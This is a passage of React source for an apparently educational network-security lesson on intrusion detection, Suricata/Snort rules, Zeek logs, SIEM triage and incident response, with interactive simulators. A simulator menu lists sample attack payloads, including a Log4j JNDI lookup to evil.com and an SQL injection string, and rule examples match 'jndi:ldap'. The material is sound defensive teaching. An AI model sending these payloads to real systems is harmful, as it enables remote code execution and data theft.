              </p>

              <div className="grid grid-cols-1 md:grid-cols-2 gap-4 my-5">
                <div className="p-4 rounded-xl bg-[#FAFAFA] border border-[#E5E5E5]">
                  <div className="text-xs font-mono font-bold text-[#C2410C] mb-1">1. SIGNATURE-BASED</div>
                  <h4 className="font-bold text-[#111111] text-sm mb-1">Deterministic Pattern Matching</h4>
                  <p className="text-xs text-[#555555] leading-relaxed mb-2">
                    Matches observed bytes or protocol sequences against explicit known indicators (e.g. Log4j <code>jndi:ldap</code>, Cobalt Strike default named pipes).
                  </p>
                  <span className="text-[10px] text-[#555555] font-mono">High Precision · Vulnerable to encoding/zero-days</span>
                </div>

                <div className="p-4 rounded-xl bg-[#FAFAFA] border border-[#E5E5E5]">
                  <div className="text-xs font-mono font-bold text-[#111111] mb-1">2. ANOMALY-BASED</div>
                  <h4 className="font-bold text-[#111111] text-sm mb-1">Statistical Baseline Deviation</h4>
                  <p className="text-xs text-[#555555] leading-relaxed mb-2">
                    Establishes historical baseline metrics (e.g. mean DNS query volume &plusmn; 3 standard deviations). Flags sudden departures from expected parameters.
                  </p>
                  <span className="text-[10px] text-[#555555] font-mono">Catches novel attacks · Susceptible to maintenance false alarms</span>
                </div>

                <div className="p-4 rounded-xl bg-[#FAFAFA] border border-[#E5E5E5]">
                  <div className="text-xs font-mono font-bold text-emerald-700 mb-1">3. BEHAVIOR-BASED</div>
                  <h4 className="font-bold text-[#111111] text-sm mb-1">Multi-Stage State Machine Sequences</h4>
                  <p className="text-xs text-[#555555] leading-relaxed mb-2">
                    Evaluates multi-event causal sequences (e.g., rapid port sweep followed by successful SSH login, immediately followed by an outbound connection on port 4444).
                  </p>
                  <span className="text-[10px] text-[#555555] font-mono">Context-aware · High confidence on complex attacks</span>
                </div>

                <div className="p-4 rounded-xl bg-[#FAFAFA] border border-[#E5E5E5]">
                  <div className="text-xs font-mono font-bold text-[#C2410C] mb-1">4. POLICY-BASED</div>
                  <h4 className="font-bold text-[#111111] text-sm mb-1">Approved Network Boundary Enforcement</h4>
                  <p className="text-xs text-[#555555] leading-relaxed mb-2">
                    Enforces enterprise structural constraints (e.g. IoT building sensors communicating directly with database servers, or cleartext HTTP on administrative subnets).
                  </p>
                  <span className="text-[10px] text-[#555555] font-mono">Zero Trust enforcement · Low false positive rate</span>
                </div>
              </div>
            </div>

            {/* 20.3 Suricata and Snort 3 Engines */}
            <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5]">
              <div className="flex items-center gap-2 mb-3">
                <span className="text-xs font-mono font-bold text-[#C2410C] bg-[#F4F4F5] px-2.5 py-1 rounded-md border border-[#E5E5E5]">
                  SECTION 20.3
                </span>
                <span className="text-xs font-semibold text-[#555555]">Sensor Internals</span>
              </div>
              <h2 className="text-2xl font-bold text-[#111111] mb-4">
                20.3 Suricata and Snort 3 Detection Engine Architecture
              </h2>
              <p className="text-[#555555] leading-relaxed mb-4">
                Both Suricata and Snort 3 follow a multi-threaded, high-throughput pipeline designed to ingest multi-gigabit traffic streams with low latency:
              </p>

              <div className="p-5 rounded-xl bg-[#111111] text-neutral-200 font-mono text-xs my-5 overflow-x-auto">
                <div className="text-neutral-400 mb-3">// 5-Stage Packet Processing Pipeline</div>
                <div className="space-y-2">
                  <div>1. <span className="text-[#C2410C] font-bold">Packet Acquisition:</span> AF_PACKET, DPDK, or PF_RING captures frames with zero-copy ring buffers.</div>
                  <div>2. <span className="text-neutral-300 font-bold">Protocol Decoding:</span> Parses Ethernet, 802.1Q, IPv4/IPv6, TCP/UDP headers and performs TCP flow stream reassembly.</div>
                  <div>3. <span className="text-[#FF8A57] font-bold">App-Layer Parsers:</span> Decodes application protocols (HTTP, TLS, DNS, SSH, SMB, DCERPC) into structured metadata buffers.</div>
                  <div>4. <span className="text-emerald-400 font-bold">Detection Engine:</span> Evaluates multi-pattern search algorithms (Aho-Corasick) to match thousands of rule fast-patterns simultaneously.</div>
                  <div>5. <span className="text-rose-400 font-bold">Action &amp; Output:</span> Drops/rejects matching frames (if inline) and logs structured JSON events to <code>eve.json</code>.</div>
                </div>
              </div>

              <p className="text-[#555555] text-sm leading-relaxed">
                Suricata provides native multithreading across CPU cores and outputs structured <strong>EVE JSON</strong> (Extensible Event Format), enabling seamless ingestion into SIEM tools like Elasticsearch, Splunk, and OpenSearch.
              </p>
            </div>

            {/* 20.4 Anatomy of Detection Rules */}
            <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5]">
              <div className="flex items-center gap-2 mb-3">
                <span className="text-xs font-mono font-bold text-[#C2410C] bg-[#F4F4F5] px-2.5 py-1 rounded-md border border-[#E5E5E5]">
                  SECTION 20.4
                </span>
                <span className="text-xs font-semibold text-[#555555]">Detection Engineering</span>
              </div>
              <h2 className="text-2xl font-bold text-[#111111] mb-4">
                20.4 Anatomy of a Detection Rule: Header, Flow, and Modifiers
              </h2>
              <p className="text-[#555555] leading-relaxed mb-4">
                A rule is divided into two distinct components: the <strong>Rule Header</strong> (which defines who and what to inspect) and the <strong>Rule Options</strong> enclosed in parentheses (which define exact match criteria, metadata, and alert IDs):
              </p>

              <div className="p-4 bg-[#111111] text-neutral-100 rounded-xl font-mono text-xs my-4 leading-relaxed overflow-x-auto">
                <span className="text-rose-400 font-bold">alert</span> <span className="text-neutral-300">tcp</span> <span className="text-emerald-400">$EXTERNAL_NET</span> any <span className="text-neutral-400">-&gt;</span> <span className="text-emerald-400">$HOME_NET</span> 80 ( <br />
                &nbsp;&nbsp;msg:<span className="text-amber-300">&quot;ET EXPLOIT Apache Log4j RCE Attempt (CVE-2021-44228)&quot;</span>;<br />
                &nbsp;&nbsp;flow:to_server,established;<br />
                &nbsp;&nbsp;content:<span className="text-amber-300">&quot;jndi:ldap&quot;</span>; nocase; fast_pattern;<br />
                &nbsp;&nbsp;classtype:attempted-admin;<br />
                &nbsp;&nbsp;sid:<span className="text-[#FF8A57]">2034001</span>; rev:<span className="text-[#FF8A57]">1</span>;<br />
                )
              </div>

              <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-3 gap-3 text-xs font-mono my-4">
                <div className="p-3 bg-[#FAFAFA] rounded-xl border border-[#E5E5E5]">
                  <span className="text-[#C2410C] font-bold block mb-1">flow:established,to_server</span>
                  <span className="text-[#555555] font-sans">Requires completed TCP 3-way handshake before inspecting payload, avoiding noise from blind SYN probes.</span>
                </div>
                <div className="p-3 bg-[#FAFAFA] rounded-xl border border-[#E5E5E5]">
                  <span className="text-[#C2410C] font-bold block mb-1">nocase &amp; fast_pattern</span>
                  <span className="text-[#555555] font-sans">Performs case-insensitive matching and designates the string for pre-filtering in the Aho-Corasick matrix.</span>
                </div>
                <div className="p-3 bg-[#FAFAFA] rounded-xl border border-[#E5E5E5]">
                  <span className="text-[#C2410C] font-bold block mb-1">sid &amp; rev</span>
                  <span className="text-[#555555] font-sans">Signature ID (&gt;1,000,000 for local custom rules) and revision number for change management.</span>
                </div>
              </div>
            </div>

            {/* 20.5 Zeek Network Telemetry */}
            <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5]">
              <div className="flex items-center gap-2 mb-3">
                <span className="text-xs font-mono font-bold text-[#C2410C] bg-[#F4F4F5] px-2.5 py-1 rounded-md border border-[#E5E5E5]">
                  SECTION 20.5
                </span>
                <span className="text-xs font-semibold text-[#555555]">Network Telemetry Engine</span>
              </div>
              <h2 className="text-2xl font-bold text-[#111111] mb-4">
                20.5 Zeek Network Telemetry &amp; Protocol Log Architecture
              </h2>
              <p className="text-[#555555] leading-relaxed mb-4">
                Unlike Suricata, which is optimized to trigger alerts on matching signatures, <strong>Zeek</strong> is a stateful protocol analysis framework. It silently records every observed conversation, transaction, DNS resolution, and certificate handshake into clean, structured, tab-separated or JSON logs:
              </p>

              <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-4 my-5">
                <div className="p-4 rounded-xl bg-[#FAFAFA] border border-[#E5E5E5]">
                  <h4 className="font-bold text-[#111111] font-mono text-xs mb-1">conn.log</h4>
                  <p className="text-xs text-[#555555] leading-relaxed">
                    Every TCP/UDP/ICMP connection: endpoints, duration, bytes in/out, protocol, service, and connection state (e.g. <code>SF</code> for normal completion, <code>S0</code> for unanswered probe).
                  </p>
                </div>
                <div className="p-4 rounded-xl bg-[#FAFAFA] border border-[#E5E5E5]">
                  <h4 className="font-bold text-[#111111] font-mono text-xs mb-1">dns.log</h4>
                  <p className="text-xs text-[#555555] leading-relaxed">
                    Every DNS query, response code (<code>NOERROR</code>, <code>NXDOMAIN</code>), query type (A, AAAA, TXT), TTL, and returned IP address answers.
                  </p>
                </div>
                <div className="p-4 rounded-xl bg-[#FAFAFA] border border-[#E5E5E5]">
                  <h4 className="font-bold text-[#111111] font-mono text-xs mb-1">http.log / ssl.log</h4>
                  <p className="text-xs text-[#555555] leading-relaxed">
                    Decoded HTTP methods, URIs, User-Agents, status codes, and TLS certificate SNI, issuer, cipher suites, and validation states.
                  </p>
                </div>
              </div>

              <div className="p-4 rounded-xl bg-[#111111] text-neutral-200 font-mono text-xs overflow-x-auto">
                <div className="text-neutral-400 mb-2">// Querying Zeek Logs with zeek-cut:</div>
                <div className="text-emerald-400">zeek-cut ts id.orig_h id.resp_h id.resp_p proto service conn_state &lt; conn.log | head -n 5</div>
                <div className="text-neutral-400 mt-2 text-[11px]">
                  1697380102.110 &nbsp;10.0.1.45 &nbsp;198.51.100.88 &nbsp;80 &nbsp;tcp &nbsp;http &nbsp;SF<br />
                  1697380110.002 &nbsp;10.0.1.45 &nbsp;198.51.100.99 &nbsp;4444 &nbsp;tcp &nbsp;- &nbsp;&nbsp;&nbsp;SF
                </div>
              </div>
            </div>

            {/* 20.6 Zeek and Suricata Complementary Fusion */}
            <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5]">
              <div className="flex items-center gap-2 mb-3">
                <span className="text-xs font-mono font-bold text-[#C2410C] bg-[#F4F4F5] px-2.5 py-1 rounded-md border border-[#E5E5E5]">
                  SECTION 20.6
                </span>
                <span className="text-xs font-semibold text-[#555555]">Sensor Fusion</span>
              </div>
              <h2 className="text-2xl font-bold text-[#111111] mb-4">
                20.6 Suricata &amp; Zeek Sensor Fusion: The Detection &amp; Context Pipeline
              </h2>
              <p className="text-[#555555] leading-relaxed mb-4">
                Suricata and Zeek are not competitors; they are complementary halves of a modern Network Security Monitoring (NSM) sensor:
              </p>
              <div className="p-5 rounded-xl bg-[#FAFAFA] border border-[#E5E5E5] text-xs text-[#555555] leading-relaxed space-y-3">
                <div className="flex items-start gap-3">
                  <ShieldAlert className="text-rose-600 shrink-0 mt-0.5" size={16} />
                  <div>
                    <strong>Suricata provides the ALARM:</strong> <em>&quot;At 14:15:02 UTC, host 10.0.1.45 sent a known Log4j exploit payload to 198.51.100.88 (Rule SID 2034001).&quot;</em>
                  </div>
                </div>
                <div className="flex items-start gap-3">
                  <Activity className="text-[#111111] shrink-0 mt-0.5" size={16} />
                  <div>
                    <strong>Zeek provides the SURROUNDING CONTEXT:</strong> <em>&quot;Host 10.0.1.45 has been online for 4 hours; 6 seconds after the Suricata alert, it resolved a dynamic DNS domain in dns.log, and opened a persistent TCP connection in conn.log that transmitted 14.2 MB over 30 minutes.&quot;</em>
                  </div>
                </div>
              </div>
            </div>

            {/* 20.7 Indicators of Compromise & Correlation */}
            <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5]">
              <div className="flex items-center gap-2 mb-3">
                <span className="text-xs font-mono font-bold text-[#C2410C] bg-[#F4F4F5] px-2.5 py-1 rounded-md border border-[#E5E5E5]">
                  SECTION 20.7
                </span>
                <span className="text-xs font-semibold text-[#555555]">Threat Intelligence</span>
              </div>
              <h2 className="text-2xl font-bold text-[#111111] mb-4">
                20.7 Indicators of Compromise (IoCs) &amp; Multi-Source Event Correlation
              </h2>
              <p className="text-[#555555] leading-relaxed mb-4">
                An <strong>Indicator of Compromise (IoC)</strong> is an observable digital artifact suggesting malicious activity. According to David Bianco&apos;s <em>Pyramid of Pain</em>, indicators vary dramatically in how difficult they are for an adversary to modify:
              </p>

              <div className="space-y-2 my-4 text-xs font-mono">
                <div className="p-2.5 rounded-xl bg-[#F4F4F5] border border-[#E5E5E5] flex justify-between items-center">
                  <span>Hash Values (SHA-256, MD5)</span>
                  <span className="text-[#555555]">Trivial for attacker to change (1 bit change = new hash)</span>
                </div>
                <div className="p-2.5 rounded-xl bg-[#F4F4F5] border border-[#E5E5E5] flex justify-between items-center">
                  <span>IP Addresses &amp; Domain Names</span>
                  <span className="text-[#555555]">Simple to change (Fast-flux, dynamic DNS, VPS hops)</span>
                </div>
                <div className="p-2.5 rounded-xl bg-amber-50 border border-amber-200 flex justify-between items-center text-amber-900 font-bold">
                  <span>Network / Host Artifacts (User-Agents, C2 URIs)</span>
                  <span>Annoying to rewrite in tools</span>
                </div>
                <div className="p-2.5 rounded-xl bg-[#F4F4F5] border border-[#E5E5E5] flex justify-between items-center text-[#111111] font-bold">
                  <span>Tools (Cobalt Strike, Mimikatz, Metasploit)</span>
                  <span>Challenging to rebuild custom alternatives</span>
                </div>
                <div className="p-2.5 rounded-xl bg-rose-100 border border-rose-300 flex justify-between items-center text-rose-950 font-bold">
                  <span>TTPs (Tactics, Techniques &amp; Procedures)</span>
                  <span>Tough! Disrupts adversary behavior and playbook</span>
                </div>
              </div>
            </div>

            {/* 20.8 SIEM Integration & Alert Triage */}
            <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5]">
              <div className="flex items-center gap-2 mb-3">
                <span className="text-xs font-mono font-bold text-[#C2410C] bg-[#F4F4F5] px-2.5 py-1 rounded-md border border-[#E5E5E5]">
                  SECTION 20.8
                </span>
                <span className="text-xs font-semibold text-[#555555]">SOC Operations</span>
              </div>
              <h2 className="text-2xl font-bold text-[#111111] mb-4">
                20.8 SIEM Ingestion, Normalization, Enrichment, and Alert Triage
              </h2>
              <p className="text-[#555555] leading-relaxed mb-4">
                A Security Information and Event Management (SIEM) platform centralizes security telemetry across thousands of endpoints and sensors through a standardized ingestion pipeline:
              </p>

              <div className="grid grid-cols-1 md:grid-cols-4 gap-3 my-5 text-xs">
                <div className="p-3 bg-[#FAFAFA] rounded-xl border border-[#E5E5E5]">
                  <span className="font-bold text-[#C2410C] block mb-1">1. Normalization</span>
                  <p className="text-[#555555]">Maps disparate sensor fields into a common schema (e.g. Elastic Common Schema ECS, Splunk CIM).</p>
                </div>
                <div className="p-3 bg-[#FAFAFA] rounded-xl border border-[#E5E5E5]">
                  <span className="font-bold text-[#C2410C] block mb-1">2. Enrichment</span>
                  <p className="text-[#555555]">Appends CMDB asset criticality (Tier 1 vs Guest), GeoIP location, and threat intel reputation.</p>
                </div>
                <div className="p-3 bg-[#FAFAFA] rounded-xl border border-[#E5E5E5]">
                  <span className="font-bold text-[#C2410C] block mb-1">3. Correlation</span>
                  <p className="text-[#555555]">Aggregates related alerts across time windows to generate unified incident cases.</p>
                </div>
                <div className="p-3 bg-[#FAFAFA] rounded-xl border border-[#E5E5E5]">
                  <span className="font-bold text-[#C2410C] block mb-1">4. Triage</span>
                  <p className="text-[#555555]">Assesses Severity vs. Confidence to prioritize analyst response without alert fatigue.</p>
                </div>
              </div>
            </div>

            {/* 20.9 Incident Containment & Recovery */}
            <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5]">
              <div className="flex items-center gap-2 mb-3">
                <span className="text-xs font-mono font-bold text-[#C2410C] bg-[#F4F4F5] px-2.5 py-1 rounded-md border border-[#E5E5E5]">
                  SECTION 20.9
                </span>
                <span className="text-xs font-semibold text-[#555555]">Incident Response</span>
              </div>
              <h2 className="text-2xl font-bold text-[#111111] mb-4">
                20.9 NIST SP 800-61 Incident Containment, Evidence Collection &amp; Recovery
              </h2>
              <p className="text-[#555555] leading-relaxed mb-4">
                Incident response must follow disciplined operational governance. The NIST SP 800-61 Rev 3 framework defines a continuous lifecycle:
              </p>

              <div className="p-5 rounded-xl bg-[#FAFAFA] border border-[#E5E5E5] space-y-3 text-xs text-[#555555] leading-relaxed">
                <div>
                  <strong className="text-[#111111]">Containment Strategy Decisions:</strong> Prior to isolating a host or executing firewall shuns, the analyst must evaluate:
                  <ul className="list-disc pl-5 mt-1 space-y-1">
                    <li>Is the threat verified, or is there a possibility of an operational false positive?</li>
                    <li>Is the affected asset mission-critical (e.g. Core Database vs individual kiosk)?</li>
                    <li>Will containment destroy volatile evidence in RAM (e.g. rebooting before memory acquisition)?</li>
                    <li>Is the containment action reversible and authorized under the approved incident response policy?</li>
                  </ul>
                </div>
              </div>
            </div>

            {/* 20.10 Detection Quality Engineering */}
            <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5]">
              <div className="flex items-center gap-2 mb-3">
                <span className="text-xs font-mono font-bold text-[#C2410C] bg-[#F4F4F5] px-2.5 py-1 rounded-md border border-[#E5E5E5]">
                  SECTION 20.10
                </span>
                <span className="text-xs font-semibold text-[#555555]">Metrics &amp; Tuning</span>
              </div>
              <h2 className="text-2xl font-bold text-[#111111] mb-4">
                20.10 Detection Quality Engineering: Precision, Recall, and Rule Tuning
              </h2>
              <p className="text-[#555555] leading-relaxed mb-4">
                A rule that triggers 1,000 alerts per hour causes severe analyst burnout and leads to genuine attacks being overlooked. Detection engineers evaluate detectors using formal statistical metrics:
              </p>

              <div className="grid grid-cols-1 md:grid-cols-3 gap-4 my-5 text-xs font-mono">
                <div className="p-4 rounded-xl bg-[#FAFAFA] border border-[#E5E5E5]">
                  <span className="text-[#555555] font-bold block mb-1">PRECISION</span>
                  <div className="text-sm font-bold text-[#111111] mb-1">TP / (TP + FP)</div>
                  <span className="text-[#555555] font-sans">Measures how many triggered alerts are genuinely malicious. Low precision = alert fatigue!</span>
                </div>
                <div className="p-4 rounded-xl bg-[#FAFAFA] border border-[#E5E5E5]">
                  <span className="text-[#555555] font-bold block mb-1">RECALL (SENSITIVITY)</span>
                  <div className="text-sm font-bold text-[#111111] mb-1">TP / (TP + FN)</div>
                  <span className="text-[#555555] font-sans">Measures what percentage of actual attacks were caught. Low recall = missed breaches!</span>
                </div>
                <div className="p-4 rounded-xl bg-[#FAFAFA] border border-[#E5E5E5]">
                  <span className="text-[#555555] font-bold block mb-1">F1-SCORE</span>
                  <div className="text-sm font-bold text-[#111111] mb-1">2 &times; (P &times; R) / (P + R)</div>
                  <span className="text-[#555555] font-sans">The harmonic mean balancing precision and recall into a single score.</span>
                </div>
              </div>
            </div>
            <NetPhase2Supplement data={PHASE2_MOD_20_DATA} />
          </div>
        )}

        {/* TAB 2: INTERACTIVE SIMULATORS */}
        {activeTab === "simulators" && (
          <div className="space-y-10">
            {/* SIMULATOR 1: Inline IPS vs Passive IDS */}
            <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5]">
              <div className="flex flex-wrap items-center justify-between gap-3 mb-4 pb-4 border-b border-[#E5E5E5]">
                <div>
                  <span className="text-xs font-mono font-bold text-[#C2410C] bg-[#F4F4F5] px-2.5 py-1 rounded-md border border-[#E5E5E5]">
                    SIMULATOR 1
                  </span>
                  <h3 className="text-xl font-bold text-[#111111] mt-2">
                    Inline IPS vs. Passive IDS Traffic Interception Sandbox
                  </h3>
                </div>
              </div>

              <div className="grid grid-cols-1 md:grid-cols-3 gap-6 mb-6">
                <div className="space-y-4">
                  <div>
                    <label className="text-xs font-bold text-[#555555] block mb-1">
                      Sensor Deployment Architecture:
                    </label>
                    <div className="grid grid-cols-2 gap-2">
                      <button
                        onClick={() => setSensorDeployment("passive")}
                        className={`py-2 rounded-xl text-xs font-bold transition cursor-pointer ${
                          sensorDeployment === "passive"
                            ? "bg-[#111111] text-white"
                            : "bg-[#F4F4F5] text-[#555555] hover:bg-[#E5E5E5]"
                        }`}
                      >
                        Passive IDS (TAP)
                      </button>
                      <button
                        onClick={() => setSensorDeployment("inline")}
                        className={`py-2 rounded-xl text-xs font-bold transition cursor-pointer ${
                          sensorDeployment === "inline"
                            ? "bg-[#111111] text-white"
                            : "bg-[#F4F4F5] text-[#555555] hover:bg-[#E5E5E5]"
                        }`}
                      >
                        Inline IPS (Bridge)
                      </button>
                    </div>
                  </div>

                  {sensorDeployment === "inline" && (
                    <div>
                      <label className="text-xs font-bold text-[#555555] block mb-1">
                        Hardware Bypass State:
                      </label>
                      <select
                        value={bypassMode}
                        onChange={(e) => setBypassMode(e.target.value)}
                        className="w-full text-xs font-semibold p-2 rounded-xl border border-[#D4D4D8] bg-white"
                      >
                        <option value="normal">Normal (Active Inline Filtering)</option>
                        <option value="fail-open">Fail-Open Bypass (Relay passes all traffic)</option>
                        <option value="fail-closed">Fail-Closed Relay (Relay drops all traffic)</option>
                      </select>
                    </div>
                  )}

                  <div>
                    <label className="text-xs font-bold text-[#555555] block mb-1">
                      Ingress Packet Payload Stream:
                    </label>
                    <select
                      value={trafficPayload}
                      onChange={(e) => setTrafficPayload(e.target.value)}
                      className="w-full text-xs font-semibold p-2.5 rounded-xl border border-[#D4D4D8] bg-white"
                    >
                      <option value="clean-web">Benign HTTP GET /index.html (Clean)</option>
                      <option value="port-scan">Horizontal SYN Port Scan (Ports 21-445)</option>
                      <option value="log4j">Log4j RCE (${"${"}jndi:ldap://evil.com/a{"}"})</option>
                      <option value="sqli">SQLi Payload (&apos; OR 1=1 UNION SELECT--)</option>
                    </select>
                  </div>

                  <button
                    onClick={runInterceptionSimulation}
                    className="w-full py-2.5 bg-[#111111] hover:bg-[#C2410C] text-white rounded-xl text-xs font-bold transition cursor-pointer flex items-center justify-center gap-2"
                  >
                    <Play size={14} />
                    Transmit Packet Stream Through Sensor
                  </button>
                </div>

                <div className="md:col-span-2 p-5 rounded-xl bg-[#FAFAFA] border border-[#E5E5E5]">
                  <div className="text-xs font-bold text-[#111111] mb-3">SENSOR HARDWARE &amp; TRAFFIC OUTCOME:</div>
                  {simRunResult ? (
                    <div className="space-y-3 font-mono text-xs">
                      <div className="grid grid-cols-2 gap-3">
                        <div className="p-3 bg-white rounded-xl border border-[#E5E5E5]">
                          <span className="text-[10px] text-[#555555] block">DESTINATION SERVER RECEIPT:</span>
                          <span
                            className={`font-bold ${
                              simRunResult.trafficColor === "emerald"
                                ? "text-emerald-600"
                                : simRunResult.trafficColor === "rose"
                                ? "text-rose-600"
                                : "text-amber-600"
                            }`}
                          >
                            {simRunResult.trafficStatus}
                          </span>
                        </div>
                        <div className="p-3 bg-white rounded-xl border border-[#E5E5E5]">
                          <span className="text-[10px] text-[#555555] block">SENSOR ACTION:</span>
                          <span
                            className={`font-bold ${
                              simRunResult.alertColor === "rose"
                                ? "text-rose-600"
                                : simRunResult.alertColor === "emerald"
                                ? "text-emerald-600"
                                : simRunResult.alertColor === "amber"
                                ? "text-amber-600"
                                : "text-[#555555]"
                            }`}
                          >
                            {simRunResult.sensorAction}
                          </span>
                        </div>
                      </div>

                      <div className="p-3 bg-white rounded-xl border border-[#E5E5E5] font-sans text-xs text-[#111111]">
                        {simRunResult.explanation}
                      </div>

                      {simRunResult.rawEvent && (
                        <div className="p-3 bg-[#111111] text-neutral-300 rounded-xl border border-[#111111] text-[11px] leading-relaxed overflow-x-auto whitespace-pre-wrap">
                          <span className="text-[#555555] block mb-1">// Structured Suricata eve.json Event:</span>
                          {simRunResult.rawEvent}
                        </div>
                      )}
                    </div>
                  ) : (
                    <div className="p-8 rounded-xl border border-dashed border-[#D4D4D8] text-center text-xs text-[#555555] font-mono">
                      Select deployment mode, payload, and click &quot;Transmit Packet Stream&quot;.
                    </div>
                  )}
                </div>
              </div>
            </div>

            {/* SIMULATOR 2: Rule Builder & Regex Matcher */}
            <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5]">
              <div className="flex flex-wrap items-center justify-between gap-3 mb-4 pb-4 border-b border-[#E5E5E5]">
                <div>
                  <span className="text-xs font-mono font-bold text-[#C2410C] bg-[#F4F4F5] px-2.5 py-1 rounded-md border border-[#E5E5E5]">
                    SIMULATOR 2
                  </span>
                  <h3 className="text-xl font-bold text-[#111111] mt-2">
                    Suricata &amp; Snort 3 Detection Rule Builder &amp; Fast-Pattern Matcher
                  </h3>
                </div>
              </div>

              <div className="grid grid-cols-1 md:grid-cols-3 gap-6 mb-6">
                <div className="space-y-3">
                  <div>
                    <label className="text-xs font-bold text-[#555555] block mb-1">Rule Action:</label>
                    <div className="grid grid-cols-3 gap-2">
                      {["alert", "drop", "pass"].map((act) => (
                        <button
                          key={act}
                          onClick={() => setRuleAction(act)}
                          className={`py-1.5 rounded-xl text-xs font-bold uppercase transition cursor-pointer ${
                            ruleAction === act ? "bg-[#111111] text-white" : "bg-[#F4F4F5] text-[#555555] hover:bg-[#E5E5E5]"
                          }`}
                        >
                          {act}
                        </button>
                      ))}
                    </div>
                  </div>

                  <div>
                    <label className="text-xs font-bold text-[#555555] block mb-1">Protocol:</label>
                    <select
                      value={ruleProto}
                      onChange={(e) => setRuleProto(e.target.value)}
                      className="w-full text-xs font-semibold p-2 rounded-xl border border-[#D4D4D8] bg-white"
                    >
                      <option value="http">http (Decoded HTTP Layer)</option>
                      <option value="tcp">tcp (Raw TCP Stream)</option>
                      <option value="dns">dns (DNS Transactions)</option>
                    </select>
                  </div>

                  <div>
                    <label className="text-xs font-bold text-[#555555] block mb-1">Match Content Substring:</label>
                    <input
                      type="text"
                      value={ruleContent}
                      onChange={(e) => setRuleContent(e.target.value)}
                      className="w-full text-xs font-mono p-2 rounded-xl border border-[#D4D4D8] bg-white"
                    />
                  </div>

                  <div className="flex items-center gap-2">
                    <input
                      type="checkbox"
                      id="nocaseCheck"
                      checked={ruleNocase}
                      onChange={(e) => setRuleNocase(e.target.checked)}
                      className="accent-[#111111] cursor-pointer"
                    />
                    <label htmlFor="nocaseCheck" className="text-xs font-bold text-[#555555] cursor-pointer">
                      Enable nocase (Case-insensitive)
                    </label>
                  </div>

                  <div>
                    <label className="text-xs font-bold text-[#555555] block mb-1">Rule Message:</label>
                    <input
                      type="text"
                      value={ruleMsg}
                      onChange={(e) => setRuleMsg(e.target.value)}
                      className="w-full text-xs p-2 rounded-xl border border-[#D4D4D8] bg-white"
                    />
                  </div>
                </div>

                <div className="md:col-span-2 space-y-4">
                  <div>
                    <div className="text-xs font-bold text-[#111111] mb-1">GENERATED SURICATA / SNORT 3 RULE:</div>
                    <pre className="p-3 bg-[#111111] text-emerald-400 rounded-xl font-mono text-xs overflow-x-auto whitespace-pre-wrap">
                      {ruleCode}
                    </pre>
                  </div>

                  <div>
                    <div className="text-xs font-bold text-[#111111] mb-1">TEST INGRESS PACKET PAYLOAD:</div>
                    <textarea
                      value={testPayloadText}
                      onChange={(e) => setTestPayloadText(e.target.value)}
                      rows={3}
                      className="w-full p-2.5 rounded-xl border border-[#D4D4D8] font-mono text-xs bg-white"
                      placeholder="Paste packet raw payload here..."
                    />
                  </div>

                  <div
                    className={`p-4 rounded-xl border text-xs font-mono flex items-center justify-between ${
                      ruleMatchEvaluation.color === "rose"
                        ? "bg-rose-50 border-rose-300 text-rose-950"
                        : ruleMatchEvaluation.color === "amber"
                        ? "bg-amber-50 border-amber-300 text-amber-950"
                        : "bg-[#F4F4F5] border-[#D4D4D8] text-[#555555]"
                    }`}
                  >
                    <div>
                      <span className="font-bold block text-sm">{ruleMatchEvaluation.actionTaken}</span>
                      <span className="text-xs opacity-90">{ruleMatchEvaluation.reason}</span>
                    </div>
                    <span className="px-3 py-1 rounded-full text-xs font-bold bg-white border border-current">
                      {ruleMatchEvaluation.matched ? "SIGNATURE MATCH" : "PASSED"}
                    </span>
                  </div>
                </div>
              </div>
            </div>

            {/* SIMULATOR 3: Zeek Telemetry & Multi-Log Correlation */}
            <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5]">
              <div className="flex flex-wrap items-center justify-between gap-3 mb-4 pb-4 border-b border-[#E5E5E5]">
                <div>
                  <span className="text-xs font-mono font-bold text-[#C2410C] bg-[#F4F4F5] px-2.5 py-1 rounded-md border border-[#E5E5E5]">
                    SIMULATOR 3
                  </span>
                  <h3 className="text-xl font-bold text-[#111111] mt-2">
                    Zeek Telemetry &amp; Multi-Log Cross-Correlation Engine
                  </h3>
                </div>

                <div className="flex items-center gap-2">
                  <span className="text-xs font-bold text-[#555555]">Filter by Connection UID:</span>
                  <select
                    value={zeekFilterUid}
                    onChange={(e) => setZeekFilterUid(e.target.value)}
                    className="text-xs font-mono font-bold p-1.5 rounded-xl border border-[#D4D4D8] bg-white"
                  >
                    <option value="ALL">Show All UIDs</option>
                    <option value="C6p0m21xZf9">UID: C6p0m21xZf9 (HTTP Exploit)</option>
                    <option value="Cy8kP34bRt2">UID: Cy8kP34bRt2 (DNS Lookup)</option>
                    <option value="Cw1nL88aQq9">UID: Cw1nL88aQq9 (C2 Exfiltration)</option>
                  </select>
                </div>
              </div>

              {/* Log Tabs / Sections */}
              <div className="space-y-4">
                {/* conn.log */}
                <div className="p-4 bg-[#FAFAFA] rounded-xl border border-[#E5E5E5]">
                  <div className="flex items-center justify-between mb-2">
                    <span className="font-mono font-bold text-xs text-[#111111]">ZEEK conn.log (Session Records)</span>
                    <span className="text-[10px] text-[#555555] font-mono">{filteredConn.length} entries</span>
                  </div>
                  <div className="overflow-x-auto">
                    <table className="w-full text-[11px] font-mono text-left bg-white rounded-xl border border-[#E5E5E5]">
                      <thead className="bg-[#F4F4F5] text-[#555555]">
                        <tr>
                          <th className="p-2">UID</th>
                          <th className="p-2">Time</th>
                          <th className="p-2">Orig &rarr; Resp</th>
                          <th className="p-2">Proto/Service</th>
                          <th className="p-2">Duration</th>
                          <th className="p-2">Bytes (Orig/Resp)</th>
                          <th className="p-2">State</th>
                          <th className="p-2">Analyst Note</th>
                        </tr>
                      </thead>
